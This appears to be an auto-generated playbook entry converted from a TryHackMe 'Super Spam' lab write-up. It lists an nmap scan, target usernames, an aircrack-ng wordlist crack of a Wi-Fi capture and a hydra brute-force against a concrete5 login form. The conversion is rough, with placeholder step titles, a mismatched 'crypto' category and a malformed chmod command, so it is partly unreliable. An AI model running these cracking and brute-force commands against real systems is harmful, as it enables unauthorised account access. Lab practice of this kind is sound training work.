---
id: challenge-super-spam-1af3d5
name: Super Spam
description: Public write-up for Super Spam.
category: crypto
triggers: [super spam, general, unknown, super, spam]
tools: [nmap, netcat, python, file, wireshark, hydra]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: slowdeb-tryhackme-8dc687ca39e9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [dcode]
---
# Super Spam

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `slowdeb-tryhackme-8dc687ca39e9.json` (`TECH-54560EBAAC02262B`)
**Source validation:** `imported`

## When to use

- Super Spam
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- superspam.thm -oN nmap.txt

-sV    →  Probe open ports to determine service
-sC    →  Scan using the default set of scripts
-p-    →  Scan all ports
-oN    →  Save the ouput of the scan in a file
```

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: Adam_Admin Donald_Dump Lucy_Loser Benjamin_Blogger

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** ftp target_ip port

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** aircrack-ng SamsNetwork.cap -w /usr/share/wordlists/rockyou.txt -w → wordlist path

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
hydra -L users.txt -p xxxxxxxx superspam.thm http-post-form "/concrete5/index.php/login/authenticate/concrete:uName=^USER^&uPassword=^PASS^&ccm_token=1629024922%3A3e10e526c4bd44ec5ebeb20ca546d598:F=Invalid username or password" -V
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

```bash
chmod +x 777 donalddump
```

## Placeholders to review

`PASS`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
